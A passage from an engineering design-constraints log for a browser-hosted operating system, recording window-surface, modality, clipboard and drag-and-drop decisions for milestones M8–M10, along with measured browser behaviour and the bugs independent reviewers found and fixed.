    reaches its parent. The destroyed window queues ONE last `WEV_DESTROYED` record before
    refusing further reads, so the process that lost a window to another process's call learns why
    rather than reading a bare errno; `bench/m7-win/controls.py --only notice-too-late` puts that
    ordering back the wrong way round and six checks move.

## M8's prerequisite experiment, measured before anything was built

219. **A TRANSFERRED `OffscreenCanvas` CANNOT REACH A PARKED PROCESS, AND `CLAUDE.md` SAID THE
    SURFACE WOULD BE ONE.** `PLAN.md` §5 and `CLAUDE.md` both carried it as a settled decision —
    "Window surfaces are transferred `OffscreenCanvas`, which is why the window ABI is `win_*`
    calls and not a `/dev/wm` device file: a file write cannot transfer a handle" — and nobody had
    measured whether the transfer can arrive. `bench/m8-surface/probe.py` measures it against a
    worker shaped like a process: one SAB, one port, and the same `Atomics.wait` park every
    blocking syscall uses (constraint 46).

    **Chrome 157, a 640×400 canvas posted while the worker was parked:**

    | the worker had the canvas | |
    | --- | --- |
    | after 400 ms of synchronous work | **no** |
    | after 600 ms parked in `Atomics.wait` | **no** — the one that decides it |
    | after awaiting one macrotask | **yes**, 594 ms after it was posted |
    | and drawing on it then | `rgba(74,155,216,255)` — it works once it is there |
    | the page's own copy afterwards | detached: "OffscreenCanvas object is detached" |

    So a transfer is not impossible — it is undeliverable **to a process that is doing anything**.
    `postMessage` needs an event-loop turn and a process turns its loop only where a program
    `await`s, which no synchronous program does and which the syscall stub cannot do (it is
    synchronous by construction). A surface delivered that way would force every drawing program
    to be async AND to yield after the call that created it, and the reply to the syscall could
    not carry it.

    **Three further consequences, each of which would have been found later and more expensively:**
    a transfer is one-way and one-shot, so the page loses the object and there is no front/back
    pair and no cheap flip; the kernel could not revoke a surface it had given away, which
    constraint 49's admission controller and constraint 17's cap both need; and a canvas living in
    a process is a releasable resource in a process, which constraint 15 forbids for the reason
    `terminate()` offers no chance to finish.

    **M8 therefore builds a KERNEL-OWNED surface driven through the syscall channel**, and
    `docs/DECISIONS.md` D31 carries the choice with what it rejected. The `win_*` calls are still
    right, but not for the reason the old sentence gave: a window needs identity, an owner and an
    fd, and none of that is a transfer.

## M8 — the window surface

220. **THE SURFACE BUDGET IS A CEILING, IT ANSWERS ENOMEM, AND IT IS GIVEN BACK.** The kernel
    allocates every surface, so it can account for one — which is the whole reason the surface is
    kernel-owned (constraint 219, `docs/DECISIONS.md` D31) and the thing M12's blur governor needs:
    an admission controller over area cannot admit against a number nobody keeps. 64 M device px
    across every window of every process, just above the 58–63 M wall gap-04 measured, and 16 M for
    any one surface — a maximized window at dpr 2 is 3.69 M (constraint 49), so one surface may be
    four of those and a typo is refused.

    **The errno carries the difference between "ask for less" and "give up".** A surface past the
    per-surface cap is **EINVAL**: it is not that the system is full, it is that no surface may be
    that big. The budget itself is **ENOMEM and never EAGAIN**, because a caller told to try again
    would try for ever — nothing is going to free the area it is waiting for.
    `bench/m8-surface/controls.py --only budget-as-einval` is that clause's control: it substitutes
    EINVAL, which collapses "the system is full" into "your argument was wrong", and the clause
    asserts ENOMEM exactly so any substitution moves it. (EAGAIN would have been the better
    substitution and is not in that file's scope, so a mutation naming it would be a
    ReferenceError and the probe would die rather than score.)

    **Revocation is the other half, and it is the half a transferred handle could not have had.**
    Destroying a window releases its area before the window goes; a resize charges the DIFFERENCE
    and not the sum, which is the defect that would exhaust a budget a program never exceeded —
    fifty resizes of one window and the system is full. Measured in a browser:
    18 window-sized surfaces granted, the 19th ENOMEM, and the same size granted again after the
    windows were destroyed.
221. **ONE CONTENT MODE PER WINDOW, and `write(2)` on a surfaced window is EINVAL.** A window shows
    text until its process asks for a surface and pixels afterwards: the page replaces the terminal
    widget with a canvas, so cells have nowhere to go. They are REFUSED rather than accepted and
    dropped — accepting bytes nobody renders is the silent loss a user cannot diagnose, and this
    repository has that defect on record three times already. A draw on the same window still
    succeeds, which is what makes the refusal about the MODE rather than about a window that
    stopped answering.
222. **A DISPLAY LIST IS ONE SYSCALL PER BATCH, AND ITS RECORD IS FIXED WIDTH.** 32 bytes — a u16
    op, a u16 flags, six i32 arguments and a reserved word — so a batch that could split an op in
    half cannot make the kernel's count and the page's replay disagree about where the next op
    starts. `DL_MAX_OPS` is DERIVED from `MAX_INLINE` (2,043 ops), never written as a number, and
    the libos splits a longer list rather than refusing it.

    **The arguments are signed and the colour slot is not.** A rectangle may legitimately start off
    the left edge of a surface, so a clamp at zero would move a shape rather than clip it; and
    `0xRRGGBBAA` with the alpha set is NEGATIVE as an i32, which a reader that forgot would decode
    as a transparent black. Both are asserted in `src/abi.mjs`'s `selfTest`.

    **The reserved word is the growth mechanism**, the same one the termios flags use: a seventh
    argument can be added without changing the record size, and a record size that changes is a
    batch the two sides count differently.
223. **A POINTER EVENT IS A WINDOW EVENT, IN SURFACE PIXELS, AND A BUTTONLESS MOVE REPLACES A TAIL
    BUTTONLESS MOVE.** The surface is scaled to its client area by CSS, so the page converts a
    browser event into the process's own coordinates — a process knows only its own surface and
    must never be handed page coordinates. That half is unchanged.
    **THIS CONSTRAINT SAID "AND A HOVER IS NOT SENT" UNTIL M19, AND ITS ARGUMENT WAS A PREDICTION
    THAT MEASURED TRUE.** It read: "**A move is sent only while a button is down**: a hover would be
    one event per `pointermove` against a 256-record queue (constraint 213), so a second of hovering
    would overflow a queue the process is being asked to drain. A program that needs hover can ask
    for it when there is a program that needs hover." It is kept here rather than deleted, the way
    `docs/DECISIONS.md` §Corrections keeps its two, because **the overflow it predicted is real and
    the thing that was wrong about it was the remedy, not the arithmetic**.
    **THE OVERFLOW IS THE APPEND'S, NOT THE HOVER'S.** Measured by `bench/m19-hover/probe.py` over
    500 driven buttonless `mouseMoved` dispatches into one `files` window, Chrome 158 headless /
    macOS 26.7.2 / Apple M2 Pro, with each world served from its own patched copy of the tree:

    | world, into a program that is NOT draining | `queued` | `coalesced` | `dropped` | ring at the end |
    | --- | --- | --- | --- | --- |
    | appended, one record per move | +501 | +0 | **+247** | 256 of 256 |
    | tail-replaced | +2 | **+499** | +0 | 4 of 256 |

    49% of the stream lost with the ring at its cap, against nothing lost and four records held. One
    of the two `queued` in the replaced world is a `WEV_FOCUS`, which is the first synthetic or
    driven mouse event into a Chrome page and must be subtracted by anyone asserting these numbers;
    Firefox queues none. Confirmed in Firefox 156 with REAL trusted input over `scripts/bidi.py`
    (`bench/m19-hover/firefox-hover.py`): `dropped +246`, `coalesced +499` — the same counts at
    **2.7× the stream rate** (6,695 ms against 17,929 ms), so the figure is a COUNT and not a rate.
    **A DRAINING PROGRAM LOSES NOTHING EITHER WAY AND COALESCES NOTHING**: `dropped +0`,
    `coalesced +0`, 501 records handed straight to a parked reader in both worlds, because there is
    no tail to replace. Which is why **a clause asserting the coalescing MUST use a held fixture**
    (`files --no-drain`) — against a draining one it is vacuous, which is constraint 298's lesson a
    second time.
    **REPLACEMENT, NOT SUMMING, AND NOT A SEPARATE EVENT KIND.** A stale hover position has no
    history worth keeping, unlike M17's wheel notches, so `Window.pushPointer`
    (`src/kernel/wins.mjs`) overwrites the tail record in place rather than accumulating into it. A
    merge returns WITHOUT calling `push`: `queued` counts records that entered the ring and
    `coalesced` the offers that did not, `unreadSince` does not restart, and no `pollWake` is needed
    because a ring already holding a record was already readable. `/proc/<pid>/win/<winid>` prints
    the absolute `queued:`/`coalesced:`/`dropped:` a check asserts.
    **`coalesced` IS NOW SHARED BY THREE MECHANISMS** — M16's client-box replacements, M17's wheel
    sums and M19's hovers — so a check that asserts a rise in it MUST settle the geometry first and
    assert the geometry count unchanged across the stream, or it is reading a resize as a hover.
224. **TWO THINGS THE FIRST M8 RUNS CORRECTED, both of which looked like failures and were not.**

    - **One colour, two renderings.** The pattern proof compared `cssColor(op.a4)` — for a canvas,
      alpha 0–1 — against a pixel read out of that canvas with `getImageData`, which reports alpha
      as a 0–255 byte. `rgba(74,155,216,1)` against `rgba(74,155,216,255)`: four clauses red over
      four pixels that were exactly right. `src/abi.mjs` now renders both from one unpacking, and
      `selfTest` asserts they differ only in the alpha.
    - **A frame report for a window that is gone is a RACE, not an error.** The page builds a frame
      when the kernel says so and reports the box its clamp settled on — but a process can create
      and destroy a window while both messages are still in the page's queue. The kernel posted an
      `error` for it, and a program that created and destroyed eighteen windows turned a green
      check red with four of them. Counted as `lateGeoms` and published in `win-state`, because a
      page reporting geometry for windows that never existed WOULD be a defect and the count is
      what tells the two apart.

225. **FOUR THINGS AN INDEPENDENT CRITIC FOUND IN M8, and the first one accepted a lie.**

    - **`win_draw` was the only handler that did not bound its byte length by `MAX_INLINE`.** It
      checked that the length matched the declared op count and nothing else — and `subarray`
      CLAMPS rather than throwing, so a caller declaring 3,000 ops with a matching length had the
      kernel charge 2,043.875 ops, the page replay 2,043 ops of whatever the region last held, and
      the call return **0**. Constraint 9's rule, missed in one place. The guard is now the
      sibling guard plus `nops > DL_MAX_OPS`, and `bench/m8-surface/greedy.mjs` asserts four
      refusals and one acceptance THROUGH `env.syscall`, because the libos would never send a
      lying count and the only way to reach the guard is to make the call it protects the kernel
      from.
    - **The page's replay truncated a torn batch**, which made `decodeDrawOps`'s own refusal
      unreachable from the only caller that matters — while the docstring three lines above
      promised the opposite. It passes the whole length now and lets it throw.
    - **A POINTER COORDINATE IS SIGNED AND THE EVENT RECORD IS NOT.** `a` and `b` are u32 because
      a key event's inline bytes and a resize's cell counts are unsigned; a capture keeps
      delivering moves after the pointer leaves the surface, so a negative x is the normal case and
      read back as 4,294,967,289. `pointerAt` in `src/abi.mjs` is the one place that is undone, the
      same way `keyBytesOf` is the one place a key's bytes are unpacked, and `selfTest` asserts
      both halves.
    - **A SURFACED WINDOW STOPPED EMITTING FOCUS EVENTS, and its keys stopped being counted.** The
      focus and blur listeners belonged to the TEXT widget the surface replaces, so a window that
      surfaced never reported another focus change for the rest of its life; and the trusted /
      synthetic key accounting lives in that widget, so a surfaced window could have satisfied a
      "real keystroke" clause with a key the page dispatched to itself — which is the distinction
      M4a's whole lesson rests on. Both are wired in `#wirePointer` now, the widget's counts are
      retired into the host's at the mode switch, and `www/m8.html` asserts the focus event.

    Four more were smaller and are fixed with them: the record size written as a literal twice
    (which admitted a fractional op count), the content-mode refusal counted as a dead frame's, a
    probe clause that asserted "something negative" where it named an errno, and a mutation whose
    name did not match its substitution.

## M9 — owner, modality, close-request

226. **THE KERNEL OWNS THE STACK, BECAUSE MODALITY HAS TO BE ENFORCED AND NOT DRAWN.** A page that
    owned the z-order could be asked to put a window above the modal that blocks it, and would —
    it has no way to know better. So `win_raise` (53) is a syscall, the kernel computes the blocker
    by walking the owner chain, and `win-stack` carries the WHOLE order to the page rather than a
    "raise this one" instruction: the two sides cannot then disagree about what is on top.
    SerenityOS's server owns the same list and computes the same thing in
    `Window::blocking_modal_window` (`docs/research/08-hobbyist-os-survey.md`).

    **INPUT SUPPRESSION IS THE OTHER HALF, and without it "modal" means only "stays on top".** A
    key or a pointer event to a blocked window is refused and counted; a resize, a focus change, a
    close request and a destroy notice are NOT, because a window that missed those would be wrong
    about the world once the modal went away. The count is in
    `/proc/<pid>/win/<winid>` as `suppressed`, because a program whose keys silently stopped
    arriving has no other way to tell that from a keyboard that stopped working.
227. **AN OWNED WINDOW IS TWO AXES, AND M9's OWN PLAN HAD ONE.** `modal ∈ {none, window, app,
    system}` describes the SCOPE — which windows are affected — and SerenityOS's enforced
    `WindowMode` describes the BEHAVIOUR: `Modeless`, `Passive`, `RenderAbove`, `Blocking`.
    `MILESTONES.md`'s ordering correction said an owned window needs both, and a tooltip and a save
    dialog are the proof: both are "owned by that window" and nothing else about them is the same.

    | | |
    | --- | --- |
    | scope | `WMODAL_WINDOW` its owner and the owner's ancestors · `WMODAL_APP` every window of the OWNER's process · `WMODAL_SYSTEM` everything outside the modal's own subtree |
    | mode | `WMODE_MODELESS` ordinary · `WMODE_PASSIVE` and `WMODE_RENDER_ABOVE` ride up with the owner and block nothing · `WMODE_BLOCKING` rides up AND refuses the raise |

    **APP SCOPE ASKS THE OWNER'S PID, NOT THE DIALOG'S**, and that is the whole point of a broker: a
    picker's dialog runs in the picker and is owned by the requesting app's window, so it is the
    APP that must be blocked. `bench/m9-modal/controls.py --only app-scope-is-own-pid` is that
    clause's control. A window with no owner may not be window- or app-modal — both scopes are
    defined by walking a chain that is not there — and `win_set` answers EINVAL rather than storing
    a modality no rule covers.

    **THE RULE IS ONE SENTENCE AND IT WAS WRITTEN BACKWARDS FOR AN HOUR.** A blocking window blocks
    nobody in ITS OWN subtree — itself and anything it owns must keep working — and beyond that its
    scope says who. The first version excluded the RAISING window's subtree instead, which is the
    same sentence read backwards, and it broke the headline case: a save dialog IS its editor's
    child, so the editor was excluded from being blocked by its own dialog. **The stack order
    looked right the whole time**, because a dialog rides up with its owner either way; what gave
    it away was typing into the blocked window and watching the characters arrive.
    `bench/m9-modal/controls.py --only backwards-subtree` is that mutation, and it moves 17 checks.
228. **A CLOSE IS A REQUEST, AND THE PAGE NO LONGER ACTS ON IT.** The X posts `WEV_CLOSE` and
    NOTHING else: the frame stands until the window's own process calls `win_destroy`. That is
    constraint 44's second half — "without a close-request event, unsaved work is discarded
    silently" — and SerenityOS does the same (`window_close_request`, and the client decides).

    **A PROCESS THAT IGNORES IT IS NOT A TRAP, and that needed nothing new.** The close event sits
    uncollected, so M7's not-responding detector starts its clock: the caption greys at 1,000 ms
    and End Process appears at 5,000. The user's escape hatch is the one that was already there —
    and it kills the PROCESS rather than removing the frame, because removing the frame would leave
    a process running with a window it still thinks it has (constraint 14).

    **M7's OWN CLOSE PROOF CHANGED WITH THIS.** It asserted that a `WEV_DESTROYED` record arrives
    as well as the close, which was right when the PAGE destroyed the window: the program learned
    by event. A program that destroys its own window is not told and does not need to be, so the
    clause now asserts that the PROGRAM is what acts — by the ids `win_destroy` returns — and the
    cross-process case, where another process's call takes your window down, is where the notice is
    still asserted.

## M9's critic — nine findings, nine fixes

An independent critic read M9 with none of this author's context and reported nine findings. Every
one was verified against the code before it was acted on, and every one became a check.

229. **`appOf` READ THE OWNER CHAIN FROM THE WRONG END, so an APP-modal dialog froze a process it
    had no relationship with.** `ancestors()` is NEAREST-FIRST, so the owner is `[0]` and the root
    is the last element; `appOf` took the last. At depth 1 those are the same number, and every
    fixture owned at depth 1.

    With `pane` (pid 10) owning `doc` (pid 20) owning an APP-modal `ask` (pid 30): the dialog
    blocked pid 10 — which owns neither of the windows in question — and left `doc`, the window it
    is modal OVER, typable and raisable above it. `bench/m9-modal/probe.mjs` carries the
    three-process chain now, and `bench/m9-modal/controls.py --only app-scope-is-own-pid` is its
    mutation.
230. **A NEW WINDOW WENT ON THE KERNEL'S STACK AND THE PAGE WAS NEVER TOLD, so it painted behind a
    window that had been clicked.** `create` pushed the id and posted only `win-create`. The
    kernel's order was RIGHT, which is the hard version of this bug: `src/wm/winhost.mjs` assigns a
    `z-index` only when it RENDERS an order, so a window that had been raised carried one and a
    window created afterwards carried none — and `z-index: auto` loses to any number.

    Reproduced by hand on `www/m7.html?live=1`: click a window, then `winopen`, and the new window
    is underneath. `win-create` is posted first and the order second, because the page resolves an
    order into frames it must already know about.
231. **`blockingFor` RAN THE WHOLE TABLE WALK PER POINTER SAMPLE.** `feed` asks it on every key and
    pointer event, and a drag streams moves while the button is down — so a `paint` stroke on a
    desktop with no modal anywhere ran `live()`, and `subtree()` with its quadratic membership
    test, per motion sample. Constraint 18 requires a sweep to be O(interested), and with nothing
    blocking the interested set is empty. `anyBlocking()` is a `for` over `byId` with an early
    return.

    **AND IT MUST NOT BE A CACHE.** The first version was an epoch counter bumped by `create`,
    `destroyTree` and `setModal`; it answered stale for every caller that writes `mode` directly,
    which the host probe does — twelve assertions about suppression went green against a kernel
    suppressing nothing. A derived value is recomputed from its source. The cost this is about was
    the subtree walk, never the mode test.
232. **A PASSIVE WINDOW RAISED DIRECTLY TOOK THE GLOBAL STACK.** `src/abi.mjs` defines PASSIVE as
    "raised WITH its owner and never above a sibling", and only the RIDER half was implemented. A
    click lands on a tooltip's frame like any other and the page posts `win-raise` for it, so a
    status bubble ended up above its owner's siblings and above other processes' windows. A raise
    of a passive window is redirected to the nearest ancestor that is not passive, and the tooltip
    comes up as the rider it is. With no such ancestor there is nothing to take the stack from, so
    it raises itself.
233. **SUPPRESSION COVERED THE CLIENT AREA AND NOT THE FRAME, so a blocked window could still be
    dragged around under its own modal.** A drag and an arrow-key move are handled page-side from
    end to end (`src/wm/window.mjs`) and never reach `feed`, and the `pointerup` posted a geometry
    the kernel accepted. That is the gesture a user tries first.

    The kernel computes the blocked set and sends it WITH the order, for the reason it sends the
    whole order rather than a "raise this one": the page renders a set it was handed and decides
    nothing. `#startDrag` and `#barKey` both refuse. The proof drives a REAL mouse drag and real
    arrow keys and reads the geometry back, and asserts the same keys DO move a window that nothing
    blocks — without that half it would pass against a key route that never worked.
234. **THE OWNERLESS-MODAL GUARD TESTED `scope === 1 || scope === 2`**, which is the enum's ORDER
    copied into a second file. `selfTest` asserts only that the scope set is dense from 0, so
    reordering it would leave that line silently guarding the wrong two scopes: an ownerless window
    would become APP-modal — blocking by a chain that is not there — and a legitimate SYSTEM-modal
    would be refused EINVAL. The guard moved into `WinMgr.setModal`, the file that names the
    scopes, and `calls.mjs` calls it.
235. **ONE COUNTER CARRIED TWO RACES.** A geometry report for a destroyed window and a CLICK for a
    destroyed window are both races the page cannot avoid, and both incremented `lateGeoms` — which
    is published as the number that tells a benign race from a page reporting geometry for windows
    that never existed. One number for two facts diagnoses neither. `lateRaises` is its own field.
236. **SYSTEM SCOPE NEEDS NO PRIVILEGE, AND THE DOCUMENTED ESCAPE DID NOT EXIST FOR IT.** Any
    program in `/usr/bin` can take `WMODAL_SYSTEM` + `WMODE_BLOCKING` and freeze every other
    window. Constraint 228 promised the recovery that was already there — End Process at 5,000 ms —
    and that is driven by UNCOLLECTED events: a process that keeps reading its own queue never goes
    stale, and the windows it froze get nothing queued either. No button appeared anywhere and the
    only way out was closing the tab.

    **The gate is not the fix, because there is nothing to gate on**: no capability system exists
    and the privileged management interface is M14's. So the GUARANTEE is the escape. End Process
    is offered on a system-modal blocker's own frame for as long as it holds that scope, whatever
    its health. `winopen -S` takes the scope so a reader can try it.

    **AND THE HATCH IS DECLARED NOT TO DEPEND ON ENFORCEMENT.** `--negative no-modal` breaks the
    blocking path, and the button must still appear: it is keyed to the scope the program ASKED
    for. A hatch that vanished when the modality path broke would fail in the one world it is for.
237. **AN EMPTY `moves` TUPLE SCORED AS A PASS.** `bench/m9-modal/controls.py` compared declared
    against moved by set difference, so a mutation declaring nothing had no missing and no extra
    and printed `ok` — which is how `app-scope-is-own-pid` broke the APP-scope rule, moved zero
    checks, and was reported as verified for as long as it existed. A control must move a NAMED
    subset, and the empty set is not one. The harness refuses it and says to give the probe a case
    the mutation breaks.

## Two bugs a reader found by USING the desktop

Neither was caught by 494 passing expectations, and the reason is the same for both: every check
reaches the filesystem and the terminal through the page's supervisor path, and a person reaches
them by typing. `bench/shell-reports/repro.py` types.

238. **A MOUNTPOINT MUST BE A REAL DIRECTORY ON THE VOLUME BENEATH IT, and it was not.** The mount
    table resolves by longest component prefix (`src/fs/mounts.mjs`), so `/usr` worked without
    existing anywhere. Two things asked the volume underneath about it, and both are what a person
    types first:

    | | |
    | --- | --- |
    | `ls /` | the root volume has no entry for `/usr`, `/proc`, `/dev`, `/tmp` or `/bench`, so the listing is EMPTY. Everything is there and nothing is visible |
    | `cd /usr/..` | normalizes to `/`, which is the root mount — and `resolveMount` hands the root volume the path WITH the `..` intact, deliberately, because it is the only filesystem that resolves `..` against a real parent and follows symlinks first. So the volume resolves `/usr/..` and answers ENOENT on `/usr` |

    **ONE FIX FOR BOTH SYMPTOMS, which is the shape of the right one**: the kernel creates each
    mountpoint as a directory (mode 0o555) before mounting over it, and the mount table stops being
    a second, invisible namespace. Done at boot and not in a fresh volume's image, because a volume
    seeded before this change exists and constraint 28 forbids reseeding it.

    A READ-ONLY VOLUME CANNOT BE GIVEN ONE, so the mount still happens and the gap is REPORTED in
    `win-state`'s `mountpoints`. `scripts/check.py --negative no-mountpoints` is the world the
    reader met: m5 goes red on exactly one expectation and the other 38 — the whole pipeline, every
    program the mount table resolves — HOLD, because nothing about executing a program depends on
    its mountpoint being visible from the directory above it.
239. **`term`'s CEILING BOUNDS IDLE TIME, NOT THE SESSION.** A second terminal opened by typing
    `term &` died after 30 seconds. Every page spawns its own terminal with `--ceiling 3600000`, so
    the only caller left on the 30-second default was a HUMAN — and that default was sized for a
    check.

    The reason a deadline exists survives the change: a stopped relay raises no error, since a
    parked `poll` and a thinking shell are both legitimate, so the relay carries its own deadline
    and reports with its counters attached. A STOPPED relay has no wakes and still reports; a relay
    being used is never stopped. The default is 30 minutes of silence.

    **AND THE CLOCK STARTS AFTER SETUP, NOT AT ENTRY.** Measured against the program's start, a
    `--ceiling 4000` terminal exited before its own window appeared: opening a pty and spawning
    `sh` takes longer than that and produces no wake while it happens. That is the kind of edge a
    small bound finds and a 30-minute one hides.

    **BOTH EDGES ARE CHECKED**, which a threshold on a continuous input owes: busy past the
    deadline must live (34 s of typing against it), and idle past it must exit (16 s of silence
    against an explicit 8 s). Without the second, "it survives being used" also describes a
    deadline that was simply deleted.

    **AND THE DESKTOP SAYS SO.** `term &` is in the hint block of every live page now, because a
    capability nobody is told about is one nobody has: the complaint was not only that a second
    terminal died, it was that there was no way to watch one program from another.

## M10 — the typed data object: clipboard and drag-and-drop

240. **A CLIPBOARD CALL WITH NO FORMAT TAG IS AN ABI DEFECT, AND `clipboard_read` /
    `clipboard_write` ARE DELETED.** `docs/designs/REVIEW-FINDINGS.md` §2 is the finding, and its
    sharpest line is not about dragging: `clipboard_write(bytes)` "leaves a receiver structurally
    unable to distinguish a pasted PNG from pasted UTF-8". Five `dataobj_*` calls replace the two —
    `create`, `set`, `get`, `offer`, `open` — and the clipboard and a drag are THE SAME OBJECT
    published to two destinations, which is why `offer` and `open` are two calls and not four.

    **THE OFFER IS A BITMASK AND THE FORMAT TABLE IS CLOSED**, which is a deliberate departure from
    the review's "registerable format table". A drop target has to decide whether it can accept a
    payload DURING the gesture, before any bytes exist, so the offer travels as one word in a
    register and in an event record's `c` field; a registry needs a call to enumerate and nothing
    yet has a use for one. Four formats: `DOBJ_TEXT`, `DOBJ_PATHS` (Windows' CF_HDROP — absolute
    paths, NUL-separated), `DOBJ_PNG` (opaque) and `DOBJ_BITMAP` (`[u32 w][u32 h]` then RGBA8).
    `src/abi.mjs` is the one place the packing lives.
241. **THE PAYLOAD IS KERNEL-OWNED, AND A DATA OBJECT IS A FILE DESCRIPTION.** Both gestures need
    the payload to outlive the process that made it, for reasons that are one sentence each: a
    clipboard whose bytes lived in the copying process is empty the moment that process exits, and
    the review's own requirement is that "the payload must be kernel-owned so a drag survives the
    source process entering DYING mid-drag".

    So the object is refcounted kernel-side and a process holds an FD — which means `close(2)`,
    `dup(2)`, spawn inheritance and reap teardown already release it and a process still holds only
    integers (constraint 15). The references are the fds, plus the clipboard slot, plus a live drag
    session, plus any uncollected drop. `www/m10.html` KILLS the copier with End Process and pastes
    afterwards; `bench/m10-data/probe.mjs` destroys the source's window mid-drag and the drop still
    lands.

    **`read(2)` AND `write(2)` ON ONE ARE -EINVAL**, which is the ABI defect stated as code: an
    untyped read of a typed object is the thing this milestone removes, so the bytes are reached by
    `dataobj_get(fd, format)` and the kind refuses rather than choosing a format for the caller.
242. **PUBLISHING SEALS.** From the moment an object reaches the clipboard or a drag session,
    `dataobj_set` answers **-EPERM**: two processes reading one object must not be shown different
    bytes, and a source that could rewrite a published payload would make "kernel-owned" a
    bookkeeping detail rather than a guarantee. -EPERM and not a silent no-op, because a program
    that believed its write landed would publish one thing and mean another.
243. **THERE IS NO `DRAG_OVER`, AND THE REASON IS ARITHMETIC.** Every drag-and-drop API this one
    borrows from streams a position event while the pointer moves. A drag IS a pointer with a
    button down, so an event per motion sample arrives at full rate — and `WIN_EVENT_CAP` is 256
    records, about a second of moves (constraint 223). `push` drops the NEWEST event, so **the
    record discarded would be the DROP itself**. Enter, leave and drop are EDGES: at most three per
    target per gesture. A target that needs continuous feedback can have it when a program needs it.

    **AND THE FOUR DRAG RECORDS ARE THE KERNEL'S TO PRODUCE.** `WinMgr.feed` is the page's route
    into a window's event queue and it REFUSES them, counted. The page reports where the pointer is
    (`drag-at`, `drag-drop`); which window is the target, whether it may be one, and what the
    payload is belong to `src/kernel/dataobj.mjs` — the same division M9 made for the stack
    (constraint 226). Without the refusal a page could post a `WEV_DROP` naming an offer no object
    carries, and a target would ask for a drop that does not exist.
244. **A DRAG NEEDS A BUTTON THE KERNEL SAW GO DOWN, AND IT IS BOUNDED BY IDLE TIME.** There is one
    pointer, so there is one drag session, and a second is **-EBUSY**. That makes an ungated session
    expensive: a program that could begin one unprompted would hold it until a pointerup that is
    never coming and refuse every other drag until then. So `dataobj_offer(DOBJ_WHERE_DRAG)` asks
    the kernel's OWN record of the pointer — `WinMgr.pointer`, written by the pointer events the
    page already feeds, and written BELOW the modal suppression so a press a modal refused is not a
    gesture a program may build on — and answers **-EPERM** when no button is down in that window.

    **AND A SUPPRESSED POINTER EVENT CLEARS THE GATE.** Found by reading the code rather than by a
    failing check, and it is a fail-open hole in a fail-closed rule: press in window A, move over a
    window a modal BLOCKS, and release there — the release is suppressed too, so the kernel would
    still believe a button was held in A and A's process could begin a drag with nothing pressed. A
    suppressed pointer event means the kernel no longer knows where the pointer is, so it records
    exactly that. `bench/m10-data/probe.mjs` asserts both edges: the stale drag is refused, and a
    fresh press arms the gate again.

    **THE BOUND IS ON IDLE TIME AND NOT ON THE GESTURE**, which is constraint 239's correction made
    before the same mistake happened twice: a slow careful drag lasts as long as the user wants and
    every motion sample re-arms `DRAG_IDLE_MS`. What it catches is a session whose pointer is gone.
    Both edges are checked in `bench/m10-data/probe.mjs`, and
    `bench/m10-data/controls.py --only session-age-bound` is the mutation that bounds the age
    instead.
245. **A DROP IS NOT RETAINED IF ITS EVENT DID NOT QUEUE.** The obvious implementation retains the
    payload, records the pending drop and reports the effect, and only then looks at whether the
    target took the record. A target whose queue is full drops its newest event — the drop — so the
    payload would be held for a collection that can never happen, charged against the budget until
    that window died, and the source would be told an effect took place: a MOVE source would then
    delete the original. The honest answer is the one a source can act on: nothing was dropped,
    effect 0, counted as `dropsLost`.

    **AND A DROP IS ONE-SHOT.** The pending reference is handed to the opener, so a target cannot
    re-open a drop it has already collected; an uncollected one is released when its window goes.
246. **THE PAYLOAD IS ACCOUNTED, AND THE TWO CEILINGS ARE TWO ERRNOS.** `DOBJ_MAX_BYTES` is one
    object's own ceiling and answers **-EFBIG**; `DOBJ_BUDGET_BYTES` is every live object's together
    and answers **-ENOMEM** — M8's budget argument applied to the other kernel-owned allocation
    (constraint 220), and -ENOMEM rather than -EAGAIN because a ceiling is not a transient. One
    errno for both is the defect M3's `truncate` shipped when it answered ENOENT where it owed
    EROFS: a program told "the system is full" by its own mistake retries for ever.
    `DOBJ_CAP` bounds live objects PER PROCESS, which is `WIN_CAP`'s shape and for its reason.
247. **A FORMAT THAT WAS NEVER OFFERED IS -ENOTSUP; AN UNKNOWN FORMAT IS -EINVAL; AND ONE THAT IS
    OFFERED AND NOT YET WRITTEN IS -ENOENT.** Three refusals and three errnos, because they are
    three facts: the first will never be readable, the second is not a format at all, and the third
    may become readable. This is where the milestone's claim lives — an image view that asked for a
    bitmap and was handed a path list is `PLAN.md` §5's own control, "the image paste must fail
    cleanly, not silently paste a path".

    **AND A PROGRAM WRITES WHAT THE KERNEL GRANTED, NOT WHAT IT ASKED FOR.** `dataobj_create`
    returns the offer it settled on and it may be narrower. The first version of
    `--negative text-only` broke everything because two programs treated a refused format as fatal:
    the clipboard was empty, the gesture never ran, and 21 of 25 clauses went red — a control
    satisfied by that verifies nothing about types. It must also never SUBSTITUTE: writing the path
    as TEXT because TEXT is what was granted is precisely the failure being prevented.
248. **A DROP'S POSITION IS IN THE WINDOW'S OWN UNIT: surface pixels for a surfaced window, CELLS
    for a text one.** Those are the two units this ABI already has — `WEV_POINTER` is surface pixels
    and `WEV_RESIZE` is cells — and a third would be a coordinate system no program asked for. One
    renderer in `src/wm/winhost.mjs`, beside the hit test that produced it.

    A consequence worth stating: **a text window cannot be a drag SOURCE**, because only a surface
    delivers pointer events to a process (M8). It can be a TARGET, because the page hit-tests any
    frame. A terminal reaches the clipboard instead, which is what `clip` is for.

## M10's critic — six findings, six fixes

An independent critic read M10 with none of this author's context and reported six findings. Every
one was verified against the code before it was acted on, and every one became a check.

249. **A `WEV_DRAG_LEAVE` IS A RETRACTION, AND A MODAL DOES NOT SUPPRESS IT.** `dragAt` resolved
    the window it was LEAVING through the same filter that decides whether a window may be a
    TARGET — so a window that was entered and then became BLOCKED mid-drag never got its leave. Its
    hover frame stayed on screen for the rest of its life and its own enter/leave counts never
    balanced again.

    It is M9's own rule read correctly (constraint 226): an ENTER offers something and is input, so
    a modal refuses it; a LEAVE retracts something already delivered, and a window that missed it
    would be wrong about the world once the modal went away — exactly as for a resize, a close
    request and a destroy notice.

    **AND THERE WAS A SECOND INSTANCE, found by reading the first.** A session that ended WITHOUT
    delivering a drop — an idle cancellation, or a drop whose event could not queue — left the
    target believing the pointer was still over it. A drop that LANDED is itself terminal and needs
    no leave beside it. `bench/m10-data/controls.py --only leave-through-targetof` and
    `--only no-leave-on-end` are the two mutations.
250. **A DATA FILE IN A PROVIDER MOUNT IS NOT EXECUTABLE, AND EVERY ROW WAS 0o555.**
    `src/kernel/providerfs.mjs` served one mode for every object, and its own comment claimed that
    this "makes `SYS_spawn`'s execute check pass here and fail on a data file". Until M10 every row
    WAS a program, so the claim could not be observed; the first three data files falsified it.
    `spawn /usr/share/logo.png` fetched 146 bytes of PNG for the kernel to evaluate as a module.

